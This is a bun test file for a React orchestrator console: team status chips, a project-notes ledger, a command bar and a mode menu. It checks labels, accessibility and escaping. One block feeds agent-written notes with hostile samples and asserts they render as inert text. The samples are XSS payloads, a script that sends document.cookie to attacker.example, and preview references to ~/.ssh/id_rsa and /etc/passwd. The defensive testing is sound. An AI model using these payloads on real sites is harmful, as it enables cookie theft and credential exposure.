import { beforeAll, describe, expect, it, mock } from 'bun:test'
import * as React from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import type { ReactElement } from 'react'
import { createInstance } from 'i18next'
import { I18nextProvider } from 'react-i18next'
import { Dialog } from '@/components/ui/dialog'
import en from '../../../../../../../packages/shared/src/i18n/locales/en.json'
import type { StripChip, StripModel } from '../orchestrator-console'

// The panel header and the command bar read the app shell context; the menus use Radix portals that
// don't render without an open trigger, so they are replaced by inline stand-ins.
// The strip reuses MappedView's glyphs, which pulls @craft-agent/ui (pdfjs worker via Vite's `?url`)
mock.module('pdfjs-dist/build/pdf.worker.min.mjs?url', () => ({ default: '' }))
mock.module('pdfjs-dist', () => ({ GlobalWorkerOptions: { workerSrc: '' }, getDocument: () => ({}) }))
mock.module('@/context/ThemeContext', () => ({ useTheme: () => ({ isDark: false }) }))
mock.module('@/context/AppShellContext', () => ({
  useAppShellContext: () => ({ isCompactMode: false, leadingAction: undefined, rightSidebarButton: undefined }),
}))
mock.module('@/components/ui/styled-dropdown', () => {
  const passthrough = ({ children }: { children?: React.ReactNode }) => <div>{children}</div>
  return {
    DropdownMenu: passthrough,
    DropdownMenuTrigger: ({ children }: { children?: React.ReactNode }) => <>{children}</>,
    DropdownMenuSub: passthrough,
    StyledDropdownMenuContent: ({ children }: { children?: React.ReactNode }) => <div role="menu">{children}</div>,
    StyledDropdownMenuItem: ({ children, disabled }: { children?: React.ReactNode; disabled?: boolean }) =>
      <button type="button" role="menuitem" disabled={disabled}>{children}</button>,
    StyledDropdownMenuSeparator: () => <hr />,
    StyledDropdownMenuSubTrigger: passthrough,
    StyledDropdownMenuSubContent: passthrough,
  }
})
mock.module('@/hooks/useProjectMode', () => ({
  useProjectMode: () => ({ busy: false, setMode: async () => true, startOrchestrator: async () => true, startFresh: async () => true }),
}))

let TooltipProvider: typeof import('@craft-agent/ui').TooltipProvider
let OrchestratorStripView: typeof import('../OrchestratorStrip').OrchestratorStripView
let OrchestratorLedger: typeof import('../OrchestratorLedger').OrchestratorLedger
let OrchestratorCommandBar: typeof import('../OrchestratorCommandBar').OrchestratorCommandBar
let ProjectListModeMenu: typeof import('../ProjectListModeMenu').ProjectListModeMenu
beforeAll(async () => {
  ;({ TooltipProvider } = await import('@craft-agent/ui'))
  ;({ OrchestratorStripView } = await import('../OrchestratorStrip'))
  ;({ OrchestratorLedger } = await import('../OrchestratorLedger'))
  ;({ OrchestratorCommandBar } = await import('../OrchestratorCommandBar'))
  ;({ ProjectListModeMenu } = await import('../ProjectListModeMenu'))
})

async function render(element: ReactElement): Promise<string> {
  const i18n = createInstance()
  await i18n.init({ lng: 'en', keySeparator: false, resources: { en: { translation: en as Record<string, string> } } })
  return renderToStaticMarkup(<I18nextProvider i18n={i18n}>{element}</I18nextProvider>)
}

const chip = (extra: Partial<StripChip> & { name: string }): StripChip =>
  ({ key: extra.name.toLowerCase(), state: 'idle', attention: false, running: false, finished: false, sessionId: `s-${extra.name}`, ...extra })
const model = (all: StripChip[], extra: Partial<StripModel> = {}): StripModel => ({
  all, inline: all.slice(0, 4), overflow: Math.max(0, all.length - 4),
  working: all.filter(c => c.state === 'working').length, attention: all.filter(c => c.attention).length, empty: all.length === 0, ...extra,
})
const noop = () => {}

describe('OrchestratorStripView', () => {
  it('two concurrent assignments of one team are two chips, each with its own task, n/N badge and session', async () => {
    const html = await render(<OrchestratorStripView onOpenSession={noop} onOpenMap={noop} model={model([
      chip({ name: 'Backend', key: 'backend', state: 'working', running: true, task: 'Build the API', sessionId: 'lead-1', assignment: { index: 1, total: 2 } }),
      chip({ name: 'Backend', key: 'backend#lead-2', state: 'working', running: true, task: 'Fix the login', sessionId: 'lead-2', assignment: { index: 2, total: 2 } }),
    ])} />)
    expect((html.match(/data-testid="strip-assignment-badge"/g) ?? []).length).toBe(2)
    expect(html).toContain('>1/2</span>')
    expect(html).toContain('>2/2</span>')
    expect(html).toContain('title="Assignment 2 of 2"')
    expect(html).toContain('aria-label="Backend, assignment 1 of 2, Working: Build the API"')
    expect(html).toContain('aria-label="Backend, assignment 2 of 2, Working: Fix the login"')
    // both chips are live buttons (neither is disabled for lack of a session)
    expect(html).not.toContain('disabled=""')
    // a team with a single assignment has no badge
    const single = await render(<OrchestratorStripView onOpenSession={noop} onOpenMap={noop} model={model([chip({ name: 'Backend', state: 'working', running: true })])} />)
    expect(single).not.toContain('strip-assignment-badge')
  })

  it('a finished chip stays: "Delivered" with a done icon and its task, muted; failed and review chips are not muted', async () => {
    const html = await render(<OrchestratorStripView onOpenSession={noop} onOpenMap={noop} initialExpanded model={model([
      chip({ name: 'Qa', key: 'qa#l', state: 'failed', attention: true, task: 'Suite broke' }),
      chip({ name: 'Docs', key: 'docs#l', state: 'needs-review', attention: true, task: 'Guide' }),
      chip({ name: 'Backend', key: 'backend#l1', state: 'idle', outcome: 'delivered', finished: true, task: 'Ship the API', assignment: { index: 1, total: 2 } }),
      chip({ name: 'Backend', key: 'backend#l2', state: 'working', running: true, task: 'Fix the login', assignment: { index: 2, total: 2 } }),
    ])} />)
    expect(html).toContain('aria-label="Backend, assignment 1 of 2, Delivered: Ship the API"')
    expect(html).toContain('>Delivered</span>')
    expect(html).toContain('lucide-circle-check')
    expect(html).not.toContain('Idle')
    // muted: only the finished chip (twice: inline and in the expanded list)
    expect((html.match(/data-finished="true"/g) ?? []).length).toBe(2)
    expect((html.match(/opacity-75/g) ?? []).length).toBe(2)
    // failed and review keep their own icons and the strong name weight
    expect(html).toContain('aria-label="Qa, Failed: Suite broke"')
    expect(html).toContain('lucide-triangle-alert')
    expect(html).toContain('lucide-flag')
    // the summary counts the finished chip in neither number
    expect(html).toContain('1 working · 2 need attention')
  })

  it('shows the empty line and no chips when no team has been used; the chat is not touched', async () => {
    const html = await render(<OrchestratorStripView model={model([])} onOpenSession={noop} onOpenMap={noop} />)
    expect(html).toContain('No teams working. Ask the orchestrator to use a team.')
    expect(html).not.toContain('<button')
    expect(html).toContain('role="region"')
    expect(html).toContain('aria-label="Active teams"')
  })

  it('summarises and names each chip with state and task; state is text, not only colour', async () => {
    const html = await render(<OrchestratorStripView onOpenSession={noop} onOpenMap={noop} model={model([
      chip({ name: 'QA', state: 'needs-input', attention: true, task: 'Approve the release checklist' }),
      chip({ name: 'Backend', state: 'working', task: 'Wiring auth', running: true }),
      chip({ name: 'Docs' }),
    ])} />)
    expect(html).toContain('1 working · 1 need attention')
    expect(html).toContain('aria-label="QA, Needs your input: Approve the release checklist"')
    expect(html).toContain('aria-label="Backend, Working: Wiring auth"')
    expect(html).toContain('aria-label="Docs, Idle"')
    expect(html).toContain('>Needs your input</span>')
    expect(html).toContain('>Working</span>')
    // summary button is a disclosure
    expect(html).toContain('aria-expanded="false"')
    // one polite live region
    expect((html.match(/aria-live="polite"/g) ?? []).length).toBe(1)
    // narrow panels keep the summary only
    expect(html).toContain('@max-[40rem]/panel:hidden')
  })

  it('caps the inline chips and offers "+N more"', async () => {
    const six = ['A', 'B', 'C', 'D', 'E', 'F'].map(name => chip({ name, state: 'working', running: true }))
    const html = await render(<OrchestratorStripView model={model(six)} onOpenSession={noop} onOpenMap={noop} />)
    expect(html).toContain('+2 more')
    expect((html.match(/aria-label="[A-F], Working"/g) ?? []).length).toBe(4)
  })

  it('expanded: lists every team vertically', async () => {
    const six = ['A', 'B', 'C', 'D', 'E', 'F'].map(name => chip({ name }))
    const html = await render(<OrchestratorStripView model={model(six)} onOpenSession={noop} onOpenMap={noop} initialExpanded />)
    expect(html).toContain('aria-expanded="true"')
    expect((html.match(/aria-label="[A-F], Idle"/g) ?? []).length).toBe(4 + 6)
  })

  it('renders team-authored text as plain text', async () => {
    const evil = '<img src=x onerror=alert(1)> **bold**'
    const html = await render(<OrchestratorStripView onOpenSession={noop} onOpenMap={noop}
      model={model([chip({ name: 'Backend', state: 'working', task: evil, running: true })])} />)
    expect(html).not.toContain('<img')
    expect(html).not.toContain('<strong>')
    expect(html).toContain('&lt;img src=x onerror=alert(1)&gt; **bold**')
  })

  it('a chip without a session is disabled, not a dead link', async () => {
    const html = await render(<OrchestratorStripView onOpenSession={noop} onOpenMap={noop}
      model={model([chip({ name: 'Backend', sessionId: undefined })])} />)
    expect(html).toMatch(/<button[^>]*disabled=""[^>]*aria-label="Backend, Idle"|<button[^>]*aria-label="Backend, Idle"[^>]*disabled=""/)
  })
})

describe('OrchestratorLedger', () => {
  it('renders nothing when the read method is missing (older server)', async () => {
    expect(await render(<OrchestratorLedger state={{ status: 'unavailable' }} />)).toBe('')
  })

  it('empty: no STATE.md yet', async () => {
    const html = await render(<OrchestratorLedger state={{ status: 'empty' }} />)
    expect(html).toContain('No project notes yet. The orchestrator keeps them as work progresses.')
    expect(html).not.toContain('aria-expanded')
  })

  it('error: one line, nothing else is affected', async () => {
    const html = await render(<OrchestratorLedger state={{ status: 'error' }} />)
    expect(html).toContain('Couldn’t read the project notes.')
    expect(html).toContain('role="status"')
  })

  it('loading: a skeleton line', async () => {
    const html = await render(<OrchestratorLedger state={{ status: 'loading' }} />)
    expect(html).toContain('data-slot="skeleton"')
  })

  it('text: collapsed shows the first three lines as plain text with a disclosure', async () => {
    const html = await render(<OrchestratorLedger state={{ status: 'ready', markdown: '# Goal\nShip v2 by Fri\n## Decisions\n- Use Postgres\n' }} />)
    expect(html).toContain('Goal · Ship v2 by Fri · Decisions …')
    expect(html).toContain('aria-expanded="false"')
    expect(html).toContain('aria-label="Show project notes"')
    expect(html).not.toContain('Use Postgres')
  })

  it('expanded: the whole ledger, as text only (no html, links or images)', async () => {
    const md = '# Goal\n<img src=x onerror=alert(1)>\n[click](javascript:alert(1)) ![p](http://example.com/p.png)\n'
    const html = await render(<OrchestratorLedger state={{ status: 'ready', markdown: md }} defaultOpen />)
    expect(html).toContain('aria-expanded="true"')
    expect(html).toContain('aria-label="Hide project notes"')
    expect(html).not.toContain('<img')
    expect(html).not.toContain('<a ')
    expect(html).toContain('&lt;img src=x onerror=alert(1)&gt;')
    expect(html).toContain('[click](javascript:alert(1))')
    expect(html).toContain('tabindex="0"')
  })
})

describe('OrchestratorLedger: hostile STATE.md (agent-written, untrusted)', () => {
  const hostile = [
    '# Notes',
    '```html-preview',
    '{"src": "/home/user/.ssh/id_rsa"}',
    '```',
    '```image-preview',
    '{"src": "/etc/passwd"}',
    '```',
    '<img src="http://attacker.example/pixel.png" onerror="alert(1)">',
    '<script>fetch("http://attacker.example/?c="+document.cookie)</script>',
    '<iframe src="http://attacker.example/"></iframe>',
    '![tracker](http://attacker.example/t.gif)',
    '[click me](javascript:alert(1))',
  ].join('\n')

  /** Only the component's own chrome may appear: no element can come out of the ledger text */
  const OWN_TAGS = new Set(['section', 'div', 'button', 'span', 'svg', 'path'])

  it.each([['collapsed', false], ['expanded', true]] as const)('%s: renders as inert text, no preview blocks, elements, links or remote loads', async (_name, open) => {
    const html = await render(<OrchestratorLedger state={{ status: 'ready', markdown: hostile }} defaultOpen={open} />)
    const tags = [...html.matchAll(/<\/?([a-zA-Z][a-zA-Z0-9-]*)/g)].map(m => m[1]!.toLowerCase())
    expect(tags.filter(t => !OWN_TAGS.has(t))).toEqual([])
    // no real tag carries an attribute that can load or navigate anywhere (the text itself is escaped)
    const realTags = [...html.matchAll(/<[^>]*>/g)].map(m => m[0])
    for (const tag of realTags) expect(tag).not.toMatch(/\s(?:src|href|srcset|data|poster|action|formaction|style|on[a-z]+)\s*=/i)
    expect(realTags.join('')).not.toContain('attacker')
  })

  it('expanded: the hostile text is shown verbatim and escaped, as text', async () => {
    const html = await render(<OrchestratorLedger state={{ status: 'ready', markdown: hostile }} defaultOpen />)
    expect(html).toContain('```html-preview')
    expect(html).toContain('&lt;img src=&quot;http://attacker.example/pixel.png&quot; onerror=&quot;alert(1)&quot;&gt;')
    expect(html).toContain('&lt;script&gt;fetch(')
    expect(html).toContain('[click me](javascript:alert(1))')
  })

  it('collapsed: the preview is stripped to words, never markup', async () => {
    const html = await render(<OrchestratorLedger state={{ status: 'ready', markdown: '<img src="http://attacker.example/p.png"><script>alert(1)</script>Real note' }} />)
    expect(html).not.toContain('attacker')
    expect(html).toContain('alert(1)Real note')
  })
})

describe('OrchestratorCommandBar', () => {
  const props = {
    project: { name: 'Acme Website', workingDirectory: '/path/to/acme' },
    onOrchestrator: true, view: 'chat' as const, hasOrchestrator: true, onViewChange: noop,
    drawerOpen: false, drawerId: 'drawer', onToggleDrawer: noop, busy: false,
    onOpenSettings: noop, onSwitchToStandard: noop, onStartFresh: noop,
  }

  it('compact project chat exposes the project, Map, and a named details dialog trigger', async () => {
    const html = await render(<Dialog><OrchestratorCommandBar {...props} compactProjectChat /></Dialog>)
    expect(html).toContain('aria-label="Acme Website · Orchestrator"')
    expect(html).toContain('aria-label="Map"')
    expect(html).toContain('aria-label="Project details"')
    expect(html).toContain('aria-haspopup="dialog"')
    expect(html).not.toContain('/path/to/acme')
    expect(html).not.toContain('aria-label="Project actions"')
  })

  it('one header: project name, Orchestrator badge, folder, Chat | Map, Sessions, menu; derived title, no rename', async () => {
    const html = await render(<OrchestratorCommandBar {...props} />)
    expect((html.match(/<h1/g) ?? []).length).toBe(1)
    expect(html).toContain('aria-label="Acme Website · Orchestrator"')
    expect(html).toContain('>Acme Website</h1>')
    expect(html).toContain('>Orchestrator</span>')
    expect(html).toContain('>acme</span>')
    expect(html).toContain('title="/path/to/acme"')
    expect(html).toContain('aria-label="Project view"')
    expect(html).toContain('aria-label="Sessions"')
    expect(html).toContain('aria-label="Project actions"')
    // no session chrome: no rename control, no status glyph, flag, labels or share
    expect(html).not.toMatch(/Rename|rename/)
    expect(html).not.toContain('Flag')
    expect(html).not.toContain('Share')
  })

  it('menu: Project settings, Switch to standard mode, Start fresh orchestrator', async () => {
    const html = await render(<OrchestratorCommandBar {...props} />)
    const items = [...html.matchAll(/role="menuitem"[^>]*>.*?<span class="flex-1">([^<]+)</g)].map(m => m[1])
    expect(items).toEqual(['Project settings', 'Switch to standard mode', 'Start fresh orchestrator'])
  })

  it('menu: "Switch provider…" sits before Start fresh when offered, and waits with the other project calls', async () => {
    const html = await render(<OrchestratorCommandBar {...props} onSwitchProvider={noop} />)
    const items = [...html.matchAll(/role="menuitem"[^>]*>.*?<span class="flex-1">([^<]+)</g)].map(m => m[1])
    expect(items).toEqual(['Project settings', 'Switch to standard mode', 'Switch provider…', 'Start fresh orchestrator'])
    const busy = await render(<OrchestratorCommandBar {...props} onSwitchProvider={noop} busy />)
    expect((busy.match(/role="menuitem" disabled=""/g) ?? []).length).toBe(3)
    // without an orchestrator to switch there is nothing to offer
    const none = await render(<OrchestratorCommandBar {...props} onSwitchProvider={noop} hasOrchestrator={false} onOrchestrator={false} />)
    expect((none.match(/role="menuitem" disabled=""/g) ?? []).length).toBe(1)
  })

  it('menu: the mode switch and Start fresh wait while a project call is in flight', async () => {
    const html = await render(<OrchestratorCommandBar {...props} busy />)
    expect((html.match(/role="menuitem" disabled=""/g) ?? []).length).toBe(2)
  })

  it('narrow panels: badge and Sessions keep an accessible name, folder hides', async () => {
    const html = await render(<OrchestratorCommandBar {...props} />)
    expect(html).toContain('@max-[40rem]/panel:sr-only')
    expect(html).toMatch(/@max-\[40rem\]\/panel:hidden[^"]*" title="\/path\/to\/acme"|title="\/path\/to\/acme"/)
  })

  it('no orchestrator: Chat | Map are disabled', async () => {
    // no orchestrator: the space is not "on" the orchestrator either
    const none = await render(<OrchestratorCommandBar {...props} hasOrchestrator={false} onOrchestrator={false} />)
    expect((none.match(/aria-pressed="false" disabled=""/g) ?? []).length).toBe(2)
    expect(none).not.toContain('aria-pressed="true"')
  })

  it('a team session below: "Back to orchestrator" and no duplicated window controls wrapper', async () => {
    const html = await render(<OrchestratorCommandBar {...props} onOrchestrator={false} onBackToOrchestrator={noop} windowControls={false} />)
    expect(html).toContain('Back to orchestrator')
    expect(html).toContain('<header')
  })
})

describe('ProjectListModeMenu (standard mode)', () => {
  it('offers "Switch to orchestrator mode" in the list header menu', async () => {
    const html = await render(<TooltipProvider><ProjectListModeMenu project={{ slug: 'acme' }} /></TooltipProvider>)
    expect(html).toContain('aria-label="Project actions"')
    expect(html).toContain('Switch to orchestrator mode')
  })
})
